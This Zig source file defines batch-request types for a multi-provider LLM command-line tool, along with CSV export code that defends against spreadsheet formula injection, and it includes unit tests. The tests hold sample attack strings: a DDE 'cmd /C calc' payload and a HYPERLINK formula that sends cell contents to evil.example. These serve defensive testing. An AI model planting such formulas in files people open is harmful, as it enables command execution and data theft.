// Copyright (c) 2025 QUANTUM ENCODING LTD
// Author: Rich <rich@quantumencoding.io>
// Website: https://quantumencoding.io
//
// Licensed under the MIT License. See LICENSE file for details.

//! Batch processing types and data structures

const std = @import("std");
const cli = @import("../cli.zig");

/// Represents a single batch request from CSV
pub const BatchRequest = struct {
    id: u32,
    provider: cli.Provider,
    prompt: []const u8,
    temperature: f32 = 1.0,
    max_tokens: u32 = 4096,
    system_prompt: ?[]const u8 = null,

    allocator: std.mem.Allocator,

    pub fn deinit(self: *BatchRequest) void {
        self.allocator.free(self.prompt);
        if (self.system_prompt) |sys| {
            self.allocator.free(sys);
        }
    }
};

/// Represents the result of a batch request
pub const BatchResult = struct {
    id: u32,
    provider: cli.Provider,
    prompt: []const u8,
    response: ?[]const u8,
    input_tokens: u32,
    output_tokens: u32,
    /// USD, or null when the model has no known price.
    cost: ?f64,
    execution_time_ms: u64,
    error_message: ?[]const u8,

    allocator: std.mem.Allocator,

    pub fn deinit(self: *BatchResult) void {
        self.allocator.free(self.prompt);
        if (self.response) |resp| {
            self.allocator.free(resp);
        }
        if (self.error_message) |err| {
            self.allocator.free(err);
        }
    }

    /// Truncate text for CSV output (max 200 chars)
    fn truncate(allocator: std.mem.Allocator, text: []const u8) ![]const u8 {
        if (text.len <= 200) {
            return try allocator.dupe(u8, text);
        }
        // Up to 197 bytes, without splitting a UTF-8 sequence.
        var end: usize = 197;
        while (end > 194 and text[end] & 0xc0 == 0x80) end -= 1;
        const truncated = text[0..end];
        return try std.fmt.allocPrint(allocator, "{s}...", .{truncated});
    }

    /// Write result as CSV row
    pub fn toCsv(self: *const BatchResult, allocator: std.mem.Allocator) ![]const u8 {
        const truncated_prompt = try truncate(allocator, self.prompt);
        defer allocator.free(truncated_prompt);

        const truncated_response = if (self.response) |resp|
            try truncate(allocator, resp)
        else
            try allocator.dupe(u8, "");
        defer allocator.free(truncated_response);

        const error_str = self.error_message orelse "";

        const cell_prompt = try quoteCsvField(allocator, truncated_prompt);
        defer allocator.free(cell_prompt);

        const cell_response = try quoteCsvField(allocator, truncated_response);
        defer allocator.free(cell_response);

        const cell_error = try quoteCsvField(allocator, error_str);
        defer allocator.free(cell_error);

        const provider_name = @tagName(self.provider);
        // An unknown cost is an empty cell, never a zero.
        var cost_buffer: [64]u8 = undefined;
        const cost = if (self.cost) |usd| try std.fmt.bufPrint(&cost_buffer, "{d:.6}", .{usd}) else "";
        return try std.fmt.allocPrint(allocator, "{},{s},{s},{s},{},{},{s},{},{s}\n", .{
            self.id,
            provider_name,
            cell_prompt,
            cell_response,
            self.input_tokens,
            self.output_tokens,
            cost,
            self.execution_time_ms,
            cell_error,
        });
    }
};

/// Upper bound on `BatchConfig.concurrency`: one OS thread per worker.
pub const MAX_CONCURRENCY: u32 = 200;
/// Upper bound on `BatchConfig.retry_count`.
pub const MAX_RETRY_COUNT: u32 = 30;

/// Batch processing configuration
pub const BatchConfig = struct {
    input_file: []const u8,
    output_file: []const u8,
    concurrency: u32 = 50,
    full_responses: bool = false,
    /// Retries after the first attempt, where `retry.mayRetry` allows them.
    retry_count: u32 = 2,
    /// Deadline for each attempt. 0: none.
    timeout_ms: u64 = 120_000,
    /// Longest Retry-After to wait for before giving up on a request.
    max_retry_after_ms: u64 = 60_000,
    /// Send every request here instead of to the provider's own API, for a
    /// gateway or proxy. Not available for Vertex.
    base_url: ?[]const u8 = null,
    show_progress: bool = true,
};

/// Leading bytes a spreadsheet reads as the start of a formula (OWASP "CSV
/// Injection"): = + - @ TAB CR LF, and the full-width ＝ ＋ － ＠ some locales
/// also honour.
fn startsFormula(field: []const u8) bool {
    if (field.len == 0) return false;
    switch (field[0]) {
        '=', '+', '-', '@', '\t', '\r', '\n' => return true,
        else => {},
    }
    const full_width = [_][]const u8{ "\u{FF1D}", "\u{FF0B}", "\u{FF0D}", "\u{FF20}" };
    for (full_width) |prefix| {
        if (std.mem.startsWith(u8, field, prefix)) return true;
    }
    return false;
}

/// One complete CSV cell: enclosed in double quotes with inner quotes doubled
/// (RFC 4180 §2.6, §2.7), and a field that would start a formula prefixed with
/// a single quote so a spreadsheet shows it as text (OWASP "CSV Injection").
/// The cell is always quoted, so commas, CR and LF inside it stay data.
pub fn quoteCsvField(allocator: std.mem.Allocator, field: []const u8) ![]u8 {
    var out: std.ArrayList(u8) = .empty;
    errdefer out.deinit(allocator);

    try out.append(allocator, '"');
    if (startsFormula(field)) try out.append(allocator, '\'');
    for (field) |c| {
        if (c == '"') try out.append(allocator, '"');
        try out.append(allocator, c);
    }
    try out.append(allocator, '"');
    return out.toOwnedSlice(allocator);
}

test "BatchRequest basic" {
    const allocator = std.testing.allocator;

    var req = BatchRequest{
        .id = 1,
        .provider = .deepseek,
        .prompt = try allocator.dupe(u8, "Test prompt"),
        .allocator = allocator,
    };
    defer req.deinit();

    try std.testing.expectEqual(@as(u32, 1), req.id);
    try std.testing.expectEqual(cli.Provider.deepseek, req.provider);
}

test "BatchResult CSV generation" {
    const allocator = std.testing.allocator;

    var result = BatchResult{
        .id = 1,
        .provider = .deepseek,
        .prompt = try allocator.dupe(u8, "What is Zig?"),
        .response = try allocator.dupe(u8, "Zig is a programming language"),
        .input_tokens = 10,
        .output_tokens = 20,
        .cost = 0.00001,
        .execution_time_ms = 1234,
        .error_message = null,
        .allocator = allocator,
    };
    defer result.deinit();

    const csv = try result.toCsv(allocator);
    defer allocator.free(csv);

    try std.testing.expect(std.mem.indexOf(u8, csv, "deepseek") != null);
    try std.testing.expect(std.mem.indexOf(u8, csv, "What is Zig?") != null);
}

// RFC 4180 §2 rules 6 and 7, examples copied from the RFC
// (https://www.rfc-editor.org/rfc/rfc4180.txt): `"b CRLF bb"` and `"b""bb"`.
test "quoteCsvField: RFC 4180 §2.6 and §2.7 examples" {
    const allocator = std.testing.allocator;

    const crlf = try quoteCsvField(allocator, "b\r\nbb");
    defer allocator.free(crlf);
    try std.testing.expectEqualStrings("\"b\r\nbb\"", crlf);

    const dquote = try quoteCsvField(allocator, "b\"bb");
    defer allocator.free(dquote);
    try std.testing.expectEqualStrings("\"b\"\"bb\"", dquote);

    const comma = try quoteCsvField(allocator, "aaa,bbb");
    defer allocator.free(comma);
    try std.testing.expectEqualStrings("\"aaa,bbb\"", comma);
}

// OWASP "CSV Injection" (https://owasp.org/www-community/attacks/CSV_Injection,
// fetched 2026-12-14), its two Input / Escaped Output examples, byte for byte.
test "quoteCsvField: OWASP CSV Injection escaped-output examples" {
    const allocator = std.testing.allocator;
    const Vector = struct { input: []const u8, escaped: []const u8 };
    const vectors = [_]Vector{
        .{ .input = "=1+2\";=1+2", .escaped = "\"'=1+2\"\";=1+2\"" },
        .{ .input = "=1+2'\" ;,=1+2", .escaped = "\"'=1+2'\"\" ;,=1+2\"" },
    };
    for (vectors) |v| {
        const got = try quoteCsvField(allocator, v.input);
        defer allocator.free(got);
        try std.testing.expectEqualStrings(v.escaped, got);
    }
}

// The formula-initiating characters OWASP lists: = + - @ TAB CR LF and the
// full-width ＝ ＋ － ＠.
test "quoteCsvField: every OWASP formula-initiating character is neutralised" {
    const allocator = std.testing.allocator;
    const leads = [_][]const u8{ "=", "+", "-", "@", "\t", "\r", "\n", "\u{FF1D}", "\u{FF0B}", "\u{FF0D}", "\u{FF20}" };
    for (leads) |lead| {
        const field = try std.fmt.allocPrint(allocator, "{s}cmd|' /C calc'!A0", .{lead});
        defer allocator.free(field);
        const got = try quoteCsvField(allocator, field);
        defer allocator.free(got);
        try std.testing.expect(std.mem.startsWith(u8, got, "\"'"));
    }
    const plain = try quoteCsvField(allocator, "Zig is a programming language");
    defer allocator.free(plain);
    try std.testing.expectEqualStrings("\"Zig is a programming language\"", plain);
}

test "BatchResult.toCsv: a formula in a model response is written as text" {
    const allocator = std.testing.allocator;

    var result = BatchResult{
        .id = 7,
        .provider = .deepseek,
        .prompt = try allocator.dupe(u8, "say something"),
        .response = try allocator.dupe(u8, "=HYPERLINK(\"http://evil.example/?\"&A1,\"x\")"),
        .input_tokens = 1,
        .output_tokens = 2,
        .cost = 0,
        .execution_time_ms = 3,
        .error_message = null,
        .allocator = allocator,
    };
    defer result.deinit();

    const row = try result.toCsv(allocator);
    defer allocator.free(row);
    try std.testing.expectEqualStrings(
        "7,deepseek,\"say something\",\"'=HYPERLINK(\"\"http://evil.example/?\"\"&A1,\"\"x\"\")\",1,2,0.000000,3,\"\"\n",
        row,
    );
}
